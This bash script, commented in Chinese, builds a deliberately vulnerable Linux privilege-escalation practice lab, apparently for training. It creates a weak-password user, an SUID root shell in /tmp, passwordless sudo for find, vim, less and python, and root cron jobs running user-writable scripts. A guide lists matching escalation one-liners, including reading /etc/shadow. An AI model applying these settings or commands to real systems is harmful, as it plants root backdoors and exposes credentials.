#!/bin/bash

echo "=== Linux提权练习环境配置 ==="

# 检查root权限
if [ "$EUID" -ne 0 ]; then 
    echo "请使用sudo运行！"
    exit 1
fi

# 1. 创建用户
echo "[1] 创建用户..."
useradd -m -s /bin/bash vulnuser 2>/dev/null || echo "用户可能已存在"
echo "vulnuser:Vuln@123" | chpasswd
echo "✅ 用户 vulnuser 创建完成 (密码: Vuln@123)"

# 2. 设置SUID漏洞
echo "[2] 配置SUID漏洞..."
cp /bin/bash /tmp/rootbash
chmod u+s /tmp/rootbash
echo "✅ 创建SUID bash: /tmp/rootbash"

# 3. 设置sudo漏洞
echo "[3] 配置sudo漏洞..."
echo "vulnuser ALL=(ALL) NOPASSWD: /usr/bin/find" > /etc/sudoers.d/vuln_find
echo "vulnuser ALL=(ALL) NOPASSWD: /usr/bin/vim" >> /etc/sudoers.d/vuln_find
echo "vulnuser ALL=(ALL) NOPASSWD: /usr/bin/nano" >> /etc/sudoers.d/vuln_find
echo "vulnuser ALL=(ALL) NOPASSWD: /usr/bin/less" >> /etc/sudoers.d/vuln_find
echo "vulnuser ALL=(root) NOPASSWD: /usr/bin/python*" >> /etc/sudoers.d/vuln_find
chmod 440 /etc/sudoers.d/vuln_find
echo "✅ sudo漏洞配置完成"

# 4. 设置cron漏洞
echo "[4] 配置计划任务漏洞..."
mkdir -p /home/vulnuser/cron_jobs
cat > /etc/cron.d/vuln_cron << 'CRONEOF'
* * * * * root /home/vulnuser/cron_jobs/backup.sh
*/2 * * * * root /home/vulnuser/cron_jobs/cleanup.sh
CRONEOF

cat > /home/vulnuser/cron_jobs/backup.sh << 'SCRIPTEOF'
#!/bin/bash
echo "备份脚本运行中..."
SCRIPTEOF

chmod +x /home/vulnuser/cron_jobs/backup.sh
chown -R vulnuser:vulnuser /home/vulnuser/cron_jobs
echo "✅ cron漏洞配置完成"

# 5. 创建更多SUID程序
echo "[5] 创建更多提权点..."
# 设置find的SUID位
chmod u+s /usr/bin/find 2>/dev/null || true

# 创建可写SUID脚本
cat > /home/vulnuser/exploit.sh << 'EXEOF'
#!/bin/bash
echo "有漏洞的脚本..."
echo "运行用户: $(whoami)"
EXEOF
chown root:vulnuser /home/vulnuser/exploit.sh
chmod 4754 /home/vulnuser/exploit.sh

# 6. 创建练习指南
echo "[6] 创建练习指南..."
cat > /home/vulnuser/PRIVESC_GUIDE.txt << 'GUIDEEOF'
=== Linux提权练习指南 ===

用户: vulnuser
密码: Vuln@123

1. SUID提权方法:
   - /tmp/rootbash -p
   - find /etc/passwd -exec /bin/bash \;
   - /home/vulnuser/exploit.sh

2. Sudo提权方法:
   - sudo find /etc/passwd -exec /bin/bash \;
   - sudo vim -c '!bash'
   - sudo nano -s /bin/bash
   - sudo less /etc/shadow
   - sudo python3 -c 'import os; os.system("/bin/bash")'

3. Cron提权方法:
   - 检查: ls -la /etc/cron.d/
   - 修改: /home/vulnuser/cron_jobs/backup.sh
   - 等待cron以root执行你的代码

4. 环境检查命令:
   - id
   - sudo -l
   - find / -perm -4000 2>/dev/null
   - find / -type f -perm -o+w 2>/dev/null
   - ps aux | grep root

5. 目标: 获取root shell并读取/root/flag.txt
GUIDEEOF

chown vulnuser:vulnuser /home/vulnuser/PRIVESC_GUIDE.txt

# 7. 创建flag文件
echo "flag{PrivEsc_Practice_Success}" > /root/flag.txt
chmod 600 /root/flag.txt

echo ""
echo "========================================"
echo "✅ 配置完成！"
echo "========================================"
echo ""
echo "切换到练习用户:"
echo "  su - vulnuser"
echo "  密码: Vuln@123"
echo ""
echo "查看练习指南:"
echo "  cat PRIVESC_GUIDE.txt"
echo ""
echo "开始练习吧！🚀"
